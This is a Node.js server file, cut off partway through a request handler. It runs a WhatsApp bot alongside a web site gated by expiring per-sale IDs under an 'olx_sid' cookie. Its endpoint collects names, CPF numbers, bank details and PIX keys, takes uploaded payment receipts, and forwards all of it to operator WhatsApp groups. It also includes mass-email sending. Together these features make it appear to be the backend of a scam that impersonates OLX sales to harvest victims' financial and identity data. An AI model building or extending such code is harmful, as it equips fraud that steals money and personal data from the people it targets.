// Variáveis globais
let conn = null;
let isConnected = false;
let qrCode = null;
let grupoAdminId = null;
let reconnectTimer = null;
let reconnectAttempts = 0;
let isConnecting = false;
let dataVendasEmMemoria = null;

const FALLBACK_WA_VERSION = [2, 3000, 1056616254];

// Inicialização do WhatsApp
const {
  default: makeWASocket,
  useMultiFileAuthState,
  DisconnectReason,
  fetchLatestBaileysVersion,
  fetchLatestWaWebVersion,
} = require("@whiskeysockets/baileys");
const pino = require("pino");
const express = require("express");
const path = require("path");
const fs = require("fs");
const crypto = require("crypto");
const multer = require("multer");
const { v4: uuidv4 } = require("uuid");

const config = require("./config.json");
const {
  resolverESalvarGrupoAdmin,
  resolverESalvarGruposClientes,
} = require("./js/whatsapp-group");

// 📧 Importar funções de email
const { enviarEmail, enviarEmMassa, iniciarMonitoramento } = require("./js/envio-email");

// Importar o módulo qrcodepagamentos
const qrcodePagamentos = require("./js/qrcodepagamentos");
const {
  salvarEvidencia,
  atualizarStatusEnvioEvidencia,
} = require("./js/evidencias");

function formatarErroWhatsApp(error) {
  const boomData = error?.data ?? error?.output?.statusCode ?? null;
  const boomMessage =
    error?.output?.payload?.message ||
    error?.message ||
    "Erro desconhecido no envio pelo WhatsApp";

  let motivoProvavel = null;
  if (boomData === 400) {
    motivoProvavel =
      "Requisição inválida (400) ao WhatsApp: verifique se o ID do grupo/destino é válido, se o bot faz parte do grupo e se a sessão está sincronizada.";
  } else if (boomData === 401 || boomData === 403) {
    motivoProvavel =
      "Sem permissão ou sessão não autorizada no WhatsApp.";
  } else if (boomData === 404) {
    motivoProvavel =
      "Destino/grupo não encontrado no WhatsApp.";
  }

  return {
    message: motivoProvavel ? `${boomMessage} — ${motivoProvavel}` : boomMessage,
    code: boomData ? `WHATSAPP_${boomData}` : (error?.code || "WHATSAPP_SEND_ERROR"),
    details: {
      protocolCode: boomData,
      isBoom: Boolean(error?.isBoom),
      rawMessage: error?.message || null,
    },
  };
}

async function resolveWhatsAppVersion() {
  // Prioriza a revisão atual do WhatsApp Web para evitar erro 405 por versão defasada no repo do Baileys
  try {
    const waWeb = await fetchLatestWaWebVersion();
    if (waWeb?.isLatest && Array.isArray(waWeb.version)) {
      return { version: waWeb.version, source: "wa-web" };
    }
  } catch (err) {
    console.warn("Erro ao buscar versão do WhatsApp Web:", err?.message || err);
  }

  try {
    const baileys = await fetchLatestBaileysVersion();
    if (baileys?.isLatest && Array.isArray(baileys.version)) {
      const version =
        baileys.version[2] >= FALLBACK_WA_VERSION[2]
          ? baileys.version
          : FALLBACK_WA_VERSION;
      return {
        version,
        source: version === baileys.version ? "baileys-repo" : "fallback",
      };
    }
  } catch (err) {
    console.warn("Erro ao buscar versão do Baileys:", err?.message || err);
  }

  return { version: FALLBACK_WA_VERSION, source: "fallback" };
}

function scheduleReconnect() {
  if (reconnectTimer) {
    clearTimeout(reconnectTimer);
  }
  const delayMs = Math.min(30000, 3000 * Math.pow(2, reconnectAttempts));
  reconnectAttempts += 1;
  console.log(`Agendando reconexão do WhatsApp em ${Math.round(delayMs / 1000)}s...`);
  reconnectTimer = setTimeout(() => {
    reconnectTimer = null;
    connectToWhatsApp();
  }, delayMs);
}

async function connectToWhatsApp() {
  if (isConnecting) return;
  isConnecting = true;

  try {
    // Usar armazenamento de autenticação em múltiplos arquivos
    const { state, saveCreds } = await useMultiFileAuthState(
      "./bot/auth_info_baileys"
    );

    // Buscar versão mais recente do WhatsApp Web (evita erro 405 Connection Failure)
    const { version, source } = await resolveWhatsAppVersion();
    console.log("baileys version", version, `(fonte: ${source})`);

    conn = makeWASocket({
      auth: state,
      version,
      logger: pino({ level: "silent" }),
    });

    // Escutar mensagens recebidas (para futuras implementações)
    const dataVendas = JSON.parse(
      fs.readFileSync(path.join(__dirname, "data", "vendas.json"), "utf8")
    );
    dataVendasEmMemoria = dataVendas;

    conn.ev.on("messages.upsert", async (m) => {
      try {
        if (!m.messages) return;
        const mek = m.messages[0];
        if (!mek.message) return;
        if (mek.key.fromMe) return;
        if (mek.key && mek.key.remoteJid === "status@broadcast") return;

        // console.log("Mensagem recebida:", mek);
        require("./bot/system/admins")(conn, mek, dataVendas);
      } catch (error) {
        console.error("Erro ao processar mensagem:", error);
      }
    });

    // Salvar credenciais quando autenticado
    conn.ev.on("creds.update", () => saveCreds());

    conn.ev.on("connection.update", (update) => {
      const { connection, lastDisconnect, qr } = update;

      // Armazenar QR code para exibi-lo na interface administrativa (se necessário)
      if (qr) {
        qrCode = qr;
        const qrcode = require("qrcode-terminal");
        qrcode.generate(qr, { small: true });
      }

      // Se conectado
      if (connection === "open") {
        isConnected = true;
        qrCode = null;
        reconnectAttempts = 0;
        if (reconnectTimer) {
          clearTimeout(reconnectTimer);
          reconnectTimer = null;
        }
        console.log("Conectado ao WhatsApp");

        resolverESalvarGrupoAdmin(conn)
          .then(async (groupId) => {
            grupoAdminId = groupId;
            config.groupAdmin = groupId;
            console.log(`Grupo administrativo configurado: ${groupId}`);
            const gruposResolvidos = await resolverESalvarGruposClientes(conn);
            console.log(
              `Grupos clientes configurados: ${gruposResolvidos.length}`,
            );
            return conn.sendMessage(groupId, {
              text: "*Conexão estabelecida com sucesso!*",
            });
          })
          .then(() => {
            console.log("Aviso de conexão enviado ao grupo administrativo.");

            // 📧 Iniciar monitoramento de respostas de email (a cada 2 minutos)
            iniciarMonitoramento(conn, enviarMensagemWhatsApp, 2, enviarBufferWhatsApp);
          })
          .catch((err) => {
            console.error("Erro ao resolver grupos ou enviar aviso de conexão:", err);
          });
      }

      // Se desconectado
      if (connection === "close") {
        isConnected = false;
        grupoAdminId = null;
        const statusCode = lastDisconnect?.error?.output?.statusCode;
        const shouldReconnect = statusCode !== DisconnectReason.loggedOut;

        console.log(
          "Conexão fechada devido a ",
          lastDisconnect?.error,
          ", reconectando: ",
          shouldReconnect
        );

        // Reconectar com backoff se não estiver deslogado
        if (shouldReconnect) {
          scheduleReconnect();
        }
      }
    });
  } catch (error) {
    console.error("Erro na conexão com WhatsApp:", error);
    scheduleReconnect();
  } finally {
    isConnecting = false;
  }
}

// Conexão do Site:
const storage = multer.diskStorage({
  destination: function (req, file, cb) {
    const uploadDir = path.join(__dirname, "uploads");
    if (!fs.existsSync(uploadDir)) {
      fs.mkdirSync(uploadDir, { recursive: true });
    }
    cb(null, uploadDir);
  },
  filename: function (req, file, cb) {
    const fileExt = path.extname(file.originalname);
    cb(null, `comprovante-${uuidv4()}${fileExt}`);
  },
});

const upload = multer({
  storage: storage,
  limits: { fileSize: 55 * 1024 * 1024 }, // 55MB limite (suporta vídeos até ~50MB)
  fileFilter: function (req, file, cb) {
    const allowedExt = /\.(jpeg|jpg|png|webp|heic|heif|pdf|mp4|m4v|mov|webm|3gp|mkv)$/i;
    const allowedMime =
      /^image\/(jpeg|jpg|png|webp|heic|heif)$|^application\/pdf$|^video\/(mp4|x-m4v|quicktime|webm|3gpp|x-matroska)$|^application\/octet-stream$/i;

    const ext = path.extname(file.originalname || "").toLowerCase();
    const mime = String(file.mimetype || "").toLowerCase();
    const extOk = allowedExt.test(ext);
    const mimeOk = allowedMime.test(mime);

    if (extOk && mimeOk) {
      return cb(null, true);
    }
    cb(
      new Error(
        `Tipo de arquivo não permitido (${file.mimetype} / ${path.extname(file.originalname)}). Envie JPEG, PNG, WEBP, HEIC, PDF, MP4, MOV, WEBM, 3GP ou MKV.`
      )
    );
  },
});

const app = express();
const PORT = process.env.PORT || 3000;

app.disable("x-powered-by");
app.set("trust proxy", 1);

// ============================================================================
// CONTROLE DE AUTORIZAÇÃO POR ID (data/vendas.json) E SESSÃO SEGURA
// ============================================================================
const VENDAS_JSON_PATH = path.join(__dirname, "data", "vendas.json");
const ACESSO_NEGADO_HTML_PATH = path.join(__dirname, "public", "acesso-negado.html");
const SESSION_COOKIE_NAME = "olx_sid";
const SESSION_TTL_MS = 12 * 60 * 60 * 1000; // 12 horas
const MAX_ACTIVE_SESSIONS = 10000;
const SESSION_SECRET =
  process.env.SESSION_SECRET || crypto.randomBytes(32).toString("hex");

const sessoesAtivas = new Map();

// Limpeza periódica de sessões expiradas
setInterval(() => {
  const agora = Date.now();
  for (const [sid, sessao] of sessoesAtivas.entries()) {
    if (agora > sessao.expiresAt) {
      sessoesAtivas.delete(sid);
    }
  }
}, 15 * 60 * 1000).unref();

/**
 * Carrega os registros atuais de data/vendas.json diretamente do disco,
 * garantindo que alterações feitas em tempo de execução sejam refletidas imediatamente.
 */
function carregarVendasAutorizadas() {
  try {
    const conteudo = fs.readFileSync(VENDAS_JSON_PATH, "utf8");
    const dados = JSON.parse(conteudo);
    return Array.isArray(dados) ? dados : [];
  } catch (error) {
    console.error("Erro ao ler data/vendas.json para validação:", error?.message || error);
    return [];
  }
}

function vendaEstaExpirada(registro, agora = Date.now()) {
  if (!registro || registro.expiraEm === undefined || registro.expiraEm === null) {
    return false;
  }
  const limite = Number(registro.expiraEm);
  return Number.isFinite(limite) && limite > 0 && limite <= agora;
}

function limparVendasExpiradas() {
  const agora = Date.now();
  const vendas = carregarVendasAutorizadas();
  const mantidas = [];
  const removidas = [];

  for (const registro of vendas) {
    if (vendaEstaExpirada(registro, agora)) {
      removidas.push(registro);
    } else {
      mantidas.push(registro);
    }
  }

  if (removidas.length === 0) {
    return 0;
  }

  try {
    const tempPath = `${VENDAS_JSON_PATH}.tmp`;
    fs.writeFileSync(tempPath, JSON.stringify(mantidas, null, 4), "utf8");
    fs.renameSync(tempPath, VENDAS_JSON_PATH);
  } catch (error) {
    console.error("Erro ao gravar data/vendas.json após limpeza:", error?.message || error);
    return 0;
  }

  const codigosRemovidos = new Set(
    removidas
      .map((item) => (typeof item?.codigo === "string" ? item.codigo : ""))
      .filter(Boolean)
  );

  // Remove também do array compartilhado em memória com bot/system/admins.js
  if (Array.isArray(dataVendasEmMemoria)) {
    for (let i = dataVendasEmMemoria.length - 1; i >= 0; i--) {
      const cod = dataVendasEmMemoria[i]?.codigo;
      if (cod && codigosRemovidos.has(cod)) {
        dataVendasEmMemoria.splice(i, 1);
      }
    }
  }

  // Encerra imediatamente qualquer sessão ativa dos IDs removidos
  for (const [sid, sessao] of sessoesAtivas.entries()) {
    if (sessao && codigosRemovidos.has(sessao.codigo)) {
      sessoesAtivas.delete(sid);
    }
  }

  for (const item of removidas) {
    console.log(
      `🗑️ ID expirado e removido: ${item.codigo || "(sem código)"} (${item.motivoExpiracao || "expiração automática"})`
    );
  }

  return removidas.length;
}

// Limpeza automática de IDs expirados a cada 1 minuto
setInterval(() => {
  limparVendasExpiradas();
}, 60 * 1000).unref();

/**
 * Valida correspondência exata com o campo "codigo" de algum registro em data/vendas.json.
 */
function buscarVendaPorCodigoExato(codigo) {
  if (typeof codigo !== "string" || codigo.length === 0) {
    return null;
  }
  const vendas = carregarVendasAutorizadas();
  const encontrada =
    vendas.find(
      (registro) =>
        registro &&
        typeof registro.codigo === "string" &&
        registro.codigo.length > 0 &&
        registro.codigo === codigo
    ) || null;
  if (encontrada && vendaEstaExpirada(encontrada)) {
    return null;
  }
  return encontrada;
}

/**
 * Extrai e decodifica com segurança o parâmetro "id" da query string original,
 * tratando sequências percent-encoded malformadas e poluição de parâmetros.
 */
function extrairParametroId(req) {
  const originalUrl =
    typeof req.originalUrl === "string" ? req.originalUrl : req.url || "";
  const qIndex = originalUrl.indexOf("?");
  if (qIndex === -1) {
    return { presente: false, formatoValido: true, valor: null };
  }

  const rawQuery = originalUrl.slice(qIndex + 1).split("#")[0];
  if (!rawQuery) {
    return { presente: false, formatoValido: true, valor: null };
  }

  const pares = rawQuery.split("&");
  const valoresId = [];
  const valoresCodigoLegado = [];

  for (const par of pares) {
    if (par === "") continue;
    const eqIdx = par.indexOf("=");
    const rawKey = eqIdx === -1 ? par : par.slice(0, eqIdx);
    const rawVal = eqIdx === -1 ? "" : par.slice(eqIdx + 1);

    let decodedKey;
    try {
      decodedKey = decodeURIComponent(rawKey.replace(/\+/g, " "));
    } catch {
      if (rawKey === "id" || rawKey === "codigo") {
        return { presente: true, formatoValido: false, valor: null };
      }
      continue;
    }

    if (decodedKey === "id" || decodedKey === "codigo") {
      if (eqIdx === -1) {
        return { presente: true, formatoValido: false, valor: "" };
      }
      try {
        const decodedVal = decodeURIComponent(rawVal.replace(/\+/g, " "));
        if (decodedKey === "id") {
          valoresId.push(decodedVal);
        } else {
          valoresCodigoLegado.push(decodedVal);
        }
      } catch {
        return { presente: true, formatoValido: false, valor: null };
      }
    }
  }

  // Prioriza estritamente ?id=CODIGO; aceita ?codigo=CODIGO apenas para compatibilidade com links de e-mails já enviados pelo bot
  const valoresEncontrados = valoresId.length > 0 ? valoresId : valoresCodigoLegado;

  if (valoresEncontrados.length === 0) {
    return { presente: false, formatoValido: true, valor: null };
  }

  if (valoresEncontrados.length > 1) {
    return { presente: true, formatoValido: false, valor: null };
  }

  // Se ambos ?id= e ?codigo= forem enviados, exige que não divirjam
  if (
    valoresId.length === 1 &&
    valoresCodigoLegado.length > 0 &&
    (valoresCodigoLegado.length > 1 || valoresCodigoLegado[0] !== valoresId[0])
  ) {
    return { presente: true, formatoValido: false, valor: null };
  }

  return {
    presente: true,
    formatoValido: true,
    valor: valoresEncontrados[0],
  };
}

function parseCookies(req) {
  const header = req.headers?.cookie;
  const resultado = Object.create(null);
  if (!header || typeof header !== "string") {
    return resultado;
  }

  const partes = header.split(";");
  for (const parte of partes) {
    const idx = parte.indexOf("=");
    if (idx <= 0) continue;
    const nome = parte.slice(0, idx).trim();
    const valorBruto = parte.slice(idx + 1).trim();
    if (!nome || resultado[nome] !== undefined) continue;
    try {
      resultado[nome] = decodeURIComponent(valorBruto);
    } catch {
      resultado[nome] = valorBruto;
    }
  }
  return resultado;
}

function assinarSessionId(sessionId) {
  const mac = crypto
    .createHmac("sha256", SESSION_SECRET)
    .update(sessionId)
    .digest("hex");
  return `${sessionId}.${mac}`;
}

function verificarAssinaturaToken(token) {
  if (typeof token !== "string") return null;
  const partes = token.split(".");
  if (partes.length !== 2) return null;

  const [sessionId, macRecebido] = partes;
  if (!/^[0-9a-f]{64}$/.test(sessionId) || !/^[0-9a-f]{64}$/.test(macRecebido)) {
    return null;
  }

  const macEsperado = crypto
    .createHmac("sha256", SESSION_SECRET)
    .update(sessionId)
    .digest("hex");

  const bufRecebido = Buffer.from(macRecebido, "hex");
  const bufEsperado = Buffer.from(macEsperado, "hex");
  if (
    bufRecebido.length !== bufEsperado.length ||
    !crypto.timingSafeEqual(bufRecebido, bufEsperado)
  ) {
    return null;
  }

  return sessionId;
}

function requisicaoHttps(req) {
  if (req.secure) return true;
  const proto = req.headers["x-forwarded-proto"];
  if (typeof proto === "string") {
    return proto.split(",")[0].trim().toLowerCase() === "https";
  }
  return false;
}

function obterOpcoesCookieSessao(req) {
  return {
    httpOnly: true,
    sameSite: "lax",
    secure: requisicaoHttps(req),
    path: "/",
    maxAge: SESSION_TTL_MS,
  };
}

function limparCookieSessao(req, res) {
  const cookies = parseCookies(req);
  const tokenAtual = cookies[SESSION_COOKIE_NAME];
  const sidAtual = verificarAssinaturaToken(tokenAtual);
  if (sidAtual) {
    sessoesAtivas.delete(sidAtual);
  }
  res.clearCookie(SESSION_COOKIE_NAME, {
    httpOnly: true,
    sameSite: "lax",
    secure: requisicaoHttps(req),
    path: "/",
  });
}

function criarSessaoAutorizada(req, res, codigoAutorizado) {
  // Remove sessão anterior do navegador, se existir
  const cookies = parseCookies(req);
  const sidAnterior = verificarAssinaturaToken(cookies[SESSION_COOKIE_NAME]);
  if (sidAnterior) {
    sessoesAtivas.delete(sidAnterior);
  }

  if (sessoesAtivas.size >= MAX_ACTIVE_SESSIONS) {
    const chaveMaisAntiga = sessoesAtivas.keys().next().value;
    if (chaveMaisAntiga) sessoesAtivas.delete(chaveMaisAntiga);
  }

  const sessionId = crypto.randomBytes(32).toString("hex");
  const agora = Date.now();
  const dadosSessao = {
    codigo: codigoAutorizado,
    createdAt: agora,
    lastAccessAt: agora,
    expiresAt: agora + SESSION_TTL_MS,
  };

  sessoesAtivas.set(sessionId, dadosSessao);
  res.cookie(
    SESSION_COOKIE_NAME,
    assinarSessionId(sessionId),
    obterOpcoesCookieSessao(req)
  );

  return { sessionId, ...dadosSessao };
}

function obterSessaoValida(req) {
  const cookies = parseCookies(req);
  const token = cookies[SESSION_COOKIE_NAME];
  if (!token) return null;

  const sessionId = verificarAssinaturaToken(token);
  if (!sessionId) return null;

  const sessao = sessoesAtivas.get(sessionId);
  if (!sessao) return null;

  const agora = Date.now();
  if (agora > sessao.expiresAt) {
    sessoesAtivas.delete(sessionId);
    return null;
  }

  // Revalida em tempo real se o código permanece autorizado em data/vendas.json
  const venda = buscarVendaPorCodigoExato(sessao.codigo);
  if (!venda) {
    sessoesAtivas.delete(sessionId);
    return null;
  }

  sessao.lastAccessAt = agora;
  return {
    sessionId,
    codigo: sessao.codigo,
    venda,
  };
}

function definirCabecalhosSemCache(res) {
  res.set({
    "Cache-Control": "no-store, no-cache, must-revalidate, private",
    Pragma: "no-cache",
    Expires: "0",
    "X-Content-Type-Options": "nosniff",
  });
}

function responderAcessoNegado(req, res) {
  definirCabecalhosSemCache(res);
  return res.status(403).sendFile(ACESSO_NEGADO_HTML_PATH);
}

function exigirAcessoAutorizado(req, res, next) {
  const paramId = extrairParametroId(req);

  if (paramId.presente) {
    if (!paramId.formatoValido || typeof paramId.valor !== "string" || paramId.valor.length === 0) {
      limparCookieSessao(req, res);
      return responderAcessoNegado(req, res);
    }

    const venda = buscarVendaPorCodigoExato(paramId.valor);
    if (!venda) {
      limparCookieSessao(req, res);
      return responderAcessoNegado(req, res);
    }

    const novaSessao = criarSessaoAutorizada(req, res, venda.codigo);
    req.vendaSessao = {
      sessionId: novaSessao.sessionId,
      codigo: venda.codigo,
      venda,
    };
    definirCabecalhosSemCache(res);
    return next();
  }

  const sessao = req.vendaSessao || obterSessaoValida(req);
  if (!sessao) {
    const cookies = parseCookies(req);
    if (cookies[SESSION_COOKIE_NAME]) {
      limparCookieSessao(req, res);
    }
    return responderAcessoNegado(req, res);
  }

  req.vendaSessao = sessao;
  definirCabecalhosSemCache(res);
  return next();
}

// Middleware para logs de requisições
app.use((req, res, next) => {
  console.log(`${new Date().toISOString()} - ${req.method} ${req.url}`);
  next();
});

// Middleware para processar JSON
app.use(express.json());

// Anexa a sessão válida (se houver) à requisição sem bloquear APIs ou recursos públicos
app.use((req, res, next) => {
  req.vendaSessao = obterSessaoValida(req);
  next();
});

// Evita retorno de HTML 403 em requisições automáticas de favicon pelo navegador
app.get("/favicon.ico", (req, res) => {
  const faviconPath = path.join(__dirname, "public", "favicon.ico");
  if (fs.existsSync(faviconPath)) {
    return res.sendFile(faviconPath);
  }
  return res.status(204).end();
});

// Servir apenas ativos públicos não-HTML de public/ (ex: config.json, imagens, CSS, JS)
// Páginas HTML nunca são entregues diretamente pelo express.static sem passar pela validação
const EXTENSOES_PUBLICAS_PERMITIDAS = new Set([
  ".css",
  ".js",
  ".mjs",
  ".json",
  ".png",
  ".jpg",
  ".jpeg",
  ".gif",
  ".svg",
  ".webp",
  ".ico",
  ".woff",
  ".woff2",
  ".ttf",
  ".eot",
  ".otf",
]);

const servirArquivosPublicos = express.static(path.join(__dirname, "public"), {
  index: false,
  redirect: false,
  dotfiles: "deny",
});

app.use((req, res, next) => {
  if (req.method !== "GET" && req.method !== "HEAD") {
    return next();
  }
  const ext = path.extname(req.path).toLowerCase();
  if (ext && EXTENSOES_PUBLICAS_PERMITIDAS.has(ext)) {
    return servirArquivosPublicos(req, res, next);
  }
  return next();
});

// Função para verificar status do WhatsApp
function verificarStatusWhatsApp() {
  console.log(
    `Status da conexão WhatsApp: ${isConnected ? "Conectado" : "Desconectado"}`
  );
  return isConnected;
}

const CONFIG_JSON_PATH = path.join(__dirname, "config.json");
const nomeGrupoCache = new Map();

function obterDestinosNotificacao(grupoOrigem) {
  const destinos = [];
  const origemLimpa =
    typeof grupoOrigem === "string" ? grupoOrigem.trim() : "";

  if (origemLimpa && origemLimpa.includes("@")) {
    destinos.push(origemLimpa);
  }
  if (grupoAdminId && !destinos.includes(grupoAdminId)) {
    destinos.push(grupoAdminId);
  }

  return destinos;
}

async function obterNomeGrupoOrigem(grupoId) {
  if (!grupoId || grupoId === grupoAdminId) {
    return null;
  }

  try {
    const configAtual = JSON.parse(fs.readFileSync(CONFIG_JSON_PATH, "utf8"));
    const gruposClientes = Array.isArray(configAtual.gruposClientes)
      ? configAtual.gruposClientes
      : [];
    const encontrado = gruposClientes.find((g) => g && g.id === grupoId);
    if (encontrado && typeof encontrado.nome === "string" && encontrado.nome.trim()) {
      const nome = encontrado.nome.trim();
      nomeGrupoCache.set(grupoId, nome);
      return nome;
    }
  } catch (error) {
    console.warn("Não foi possível ler config.json para nome do grupo:", error?.message || error);
  }

  if (nomeGrupoCache.has(grupoId)) {
    return nomeGrupoCache.get(grupoId);
  }

  if (conn && isConnected && grupoId.endsWith("@g.us")) {
    try {
      const meta = await conn.groupMetadata(grupoId);
      if (meta && typeof meta.subject === "string" && meta.subject.trim()) {
        const nome = meta.subject.trim();
        nomeGrupoCache.set(grupoId, nome);
        return nome;
      }
    } catch (error) {
      console.warn("Não foi possível obter metadata do grupo:", grupoId, error?.message || error);
    }
  }

  return grupoId;
}

function buscarVendaDaRequisicao(req, ...candidatosCodigo) {
  const vendasData = carregarVendasAutorizadas();
  for (const cand of candidatosCodigo) {
    if (typeof cand !== "string") continue;
    const cod = cand.trim();
    if (!cod || cod === "Não informado" || cod === "Não informada") continue;
    const encontrada = vendasData.find(
      (v) => v && typeof v.codigo === "string" && v.codigo.trim() === cod
    );
    if (encontrada) return encontrada;
  }
  return req?.vendaSessao?.venda || null;
}

async function enviarConteudoParaDestinos(destinos, montarConteudo, opcoes = {}) {
  const grupoOrigem =
    typeof opcoes.grupoOrigem === "string" ? opcoes.grupoOrigem.trim() : "";
  const deveIdentificarOrigem =
    Boolean(grupoOrigem) && Boolean(grupoAdminId) && grupoOrigem !== grupoAdminId;
  const nomeGrupoOrigem = deveIdentificarOrigem
    ? await obterNomeGrupoOrigem(grupoOrigem)
    : null;

  let enviados = 0;
  let ultimoErro = null;

  for (const destino of destinos) {
    const ehCopiaAdmin = deveIdentificarOrigem && destino === grupoAdminId;
    const content = montarConteudo({ destino, ehCopiaAdmin, nomeGrupoOrigem });

    try {
      await conn.sendMessage(destino, content);
      enviados += 1;
      console.log(`Mensagem/arquivo enviado com sucesso para: ${destino}`);
    } catch (erroEnvio) {
      if (content && content.mentions) {
        try {
          console.error(
            `Erro ao enviar com menção para ${destino}, tentando sem menção:`,
            erroEnvio?.message || erroEnvio
          );
          const semMencao = { ...content };
          delete semMencao.mentions;
          await conn.sendMessage(destino, semMencao);
          enviados += 1;
          console.log(`Mensagem/arquivo enviado sem menção para: ${destino}`);
          continue;
        } catch (erroSemMencao) {
          ultimoErro = erroSemMencao;
        }
      } else {
        ultimoErro = erroEnvio;
      }

      console.error(`Erro detalhado ao enviar para ${destino}:`, {
        ...formatarErroWhatsApp(ultimoErro),
        destino,
        stack: ultimoErro?.stack,
      });
    }
  }

  return { enviados, ultimoErro };
}

// Função melhorada para enviar mensagem WhatsApp
async function enviarMensagemWhatsApp(mensagem, opcoes = {}) {
  console.log("Iniciando envio de mensagem WhatsApp...");

  try {
    if (!isConnected || !conn) {
      console.error("WhatsApp não está conectado. Status:", isConnected);
      return {
        success: false,
        code: "WHATSAPP_DISCONNECTED",
        message: "WhatsApp não está conectado",
        details: { isConnected: Boolean(isConnected), hasConn: Boolean(conn) },
      };
    }

    const destinos = obterDestinosNotificacao(opcoes.grupoOrigem);
    if (destinos.length === 0) {
      return {
        success: false,
        code: "MISSING_RECIPIENT",
        message: "Nenhum grupo administrativo resolvido. Verifique config.json['groupAdmin'].",
        details: { grupoAdminId, grupoOrigem: opcoes.grupoOrigem || null },
      };
    }

    const mentions =
      Array.isArray(opcoes.mentions) && opcoes.mentions.length > 0
        ? opcoes.mentions
        : null;

    console.log(`Enviando mensagem aos destinos: ${destinos.join(", ")}`);
    const { enviados, ultimoErro } = await enviarConteudoParaDestinos(
      destinos,
      ({ ehCopiaAdmin, nomeGrupoOrigem }) => {
        const textoFinal =
          ehCopiaAdmin && nomeGrupoOrigem
            ? `📍 *Grupo:* ${nomeGrupoOrigem}\n\n${mensagem}`
            : mensagem;
        const payload = { text: textoFinal };
        if (mentions) payload.mentions = mentions;
        return payload;
      },
      opcoes
    );

    if (enviados > 0) {
      return { success: true, message: "Mensagem enviada com sucesso" };
    }

    const infoErro = formatarErroWhatsApp(ultimoErro);
    return {
      success: false,
      message: infoErro.message,
      error: infoErro.message,
      code: infoErro.code,
      details: infoErro.details,
    };
  } catch (error) {
    const infoErro = formatarErroWhatsApp(error);
    console.error("Erro detalhado ao enviar mensagem:", {
      ...infoErro,
      grupoAdminId,
      grupoOrigem: opcoes.grupoOrigem || null,
      stack: error?.stack,
    });

    return {
      success: false,
      message: infoErro.message,
      error: infoErro.message,
      code: infoErro.code,
      details: infoErro.details,
    };
  }
}

// Função para enviar buffer (imagem, vídeo ou documento) pelo WhatsApp
async function enviarBufferWhatsApp(
  fileBuffer,
  contentType,
  fileName,
  caption,
  mentions = [],
  opcoes = {}
) {
  console.log("Iniciando envio de mídia/documento WhatsApp...", { fileName, contentType });

  try {
    if (!isConnected || !conn) {
      console.error("WhatsApp não está conectado. Status:", isConnected);
      return {
        success: false,
        code: "WHATSAPP_DISCONNECTED",
        message: "WhatsApp não está conectado",
        details: null,
      };
    }

    const destinos = obterDestinosNotificacao(opcoes.grupoOrigem);
    if (destinos.length === 0) {
      return {
        success: false,
        code: "MISSING_RECIPIENT",
        message: "Nenhum grupo administrativo resolvido. Verifique config.json['groupAdmin'].",
        details: { grupoAdminId, grupoOrigem: opcoes.grupoOrigem || null },
      };
    }

    const mime = (contentType || "").toLowerCase();
    const ext = path.extname(fileName || "").toLowerCase();

    console.log(`Enviando arquivo aos destinos: ${destinos.join(", ")}`, { fileName, mime });
    const { enviados, ultimoErro } = await enviarConteudoParaDestinos(
      destinos,
      ({ ehCopiaAdmin, nomeGrupoOrigem }) => {
        const captionFinal =
          ehCopiaAdmin && nomeGrupoOrigem
            ? `📍 *Grupo:* ${nomeGrupoOrigem}${caption ? `\n\n${caption}` : ""}`
            : caption;

        let messageContent;
        if (mime.startsWith("image/") || /\.(jpeg|jpg|png|gif|webp)$/i.test(ext)) {
          messageContent = {
            image: fileBuffer,
            mimetype: mime || undefined,
            caption: captionFinal,
          };
        } else if (mime.startsWith("video/") || /\.(mp4|mov|avi|mkv|webm)$/i.test(ext)) {
          messageContent = {
            video: fileBuffer,
            mimetype: mime || (ext === ".mov" ? "video/quicktime" : "video/mp4"),
            caption: captionFinal,
          };
        } else if (mime.startsWith("audio/") || /\.(mp3|ogg|wav|m4a)$/i.test(ext)) {
          messageContent = {
            audio: fileBuffer,
            mimetype: mime || "audio/mpeg",
          };
        } else {
          messageContent = {
            document: fileBuffer,
            mimetype: mime || "application/octet-stream",
            fileName: fileName || "anexo",
            caption: captionFinal,
          };
        }

        if (Array.isArray(mentions) && mentions.length > 0 && !mime.startsWith("audio/")) {
          messageContent.mentions = mentions;
        }

        return messageContent;
      },
      opcoes
    );

    if (enviados > 0) {
      return { success: true, message: "Arquivo enviado com sucesso" };
    }

    const infoErro = formatarErroWhatsApp(ultimoErro);
    return {
      success: false,
      message: infoErro.message,
      error: infoErro.message,
      code: infoErro.code,
      details: infoErro.details,
    };
  } catch (error) {
    const infoErro = formatarErroWhatsApp(error);
    console.error("Erro ao enviar arquivo:", {
      ...infoErro,
      grupoAdminId,
      grupoOrigem: opcoes.grupoOrigem || null,
      fileName,
    });

    return {
      success: false,
      message: infoErro.message,
      error: infoErro.message,
      code: infoErro.code,
      details: infoErro.details,
    };
  }
}

// Função para enviar arquivo pelo WhatsApp
async function enviarArquivoWhatsApp(filePath, caption, mentions = [], opcoes = {}) {
  console.log("Iniciando envio de arquivo WhatsApp...");

  if (!fs.existsSync(filePath)) {
    console.error(`Arquivo não encontrado: ${filePath}`);
    return {
      success: false,
      code: "FILE_NOT_FOUND",
      message: "Arquivo não encontrado",
      details: { filePath },
    };
  }

  const fileBuffer = fs.readFileSync(filePath);
  const fileExt = path.extname(filePath).toLowerCase();
  const fileName = path.basename(filePath);
  const mimeMap = {
    ".pdf": "application/pdf",
    ".mp4": "video/mp4",
    ".mov": "video/quicktime",
    ".png": "image/png",
    ".jpg": "image/jpeg",
    ".jpeg": "image/jpeg",
  };

  return enviarBufferWhatsApp(
    fileBuffer,
    mimeMap[fileExt] || "application/octet-stream",
    fileName,
    caption,
    mentions,
    opcoes
  );
}

function responderFalhaWhatsApp(res, resultado, fallbackMsg) {
  const httpStatus = resultado?.code === "WHATSAPP_400" ? 400 : 500;
  const codigoErro = resultado?.code || "WHATSAPP_SEND_ERROR";
  const detalheErro =
    resultado?.message || fallbackMsg || "Falha não especificada no WhatsApp";

  console.error("Falha no envio WhatsApp:", {
    codigoErro,
    detalheErro,
    details: resultado?.details,
  });

  return res.status(httpStatus).json({
    success: false,
    message: detalheErro,
    error: detalheErro,
    code: codigoErro,
    details: resultado?.details ?? null,
  });
}

// Endpoint para receber dados bancários e enviar para WhatsApp
app.post("/api/enviar-dados-bancarios", async (req, res) => {
  console.log("Recebendo requisição para enviar dados bancários");

  try {
    const dados = req.body || {};
    console.log("Dados recebidos:", JSON.stringify(dados));

    const camposObrigatorios = [
      "nome",
      "email",
      "telefone",
      "cpf",
      "banco",
      "pix_tipo",
      "pix_chave",
    ];
    const camposFaltando = camposObrigatorios.filter((campo) => !dados[campo]);

    if (camposFaltando.length > 0) {
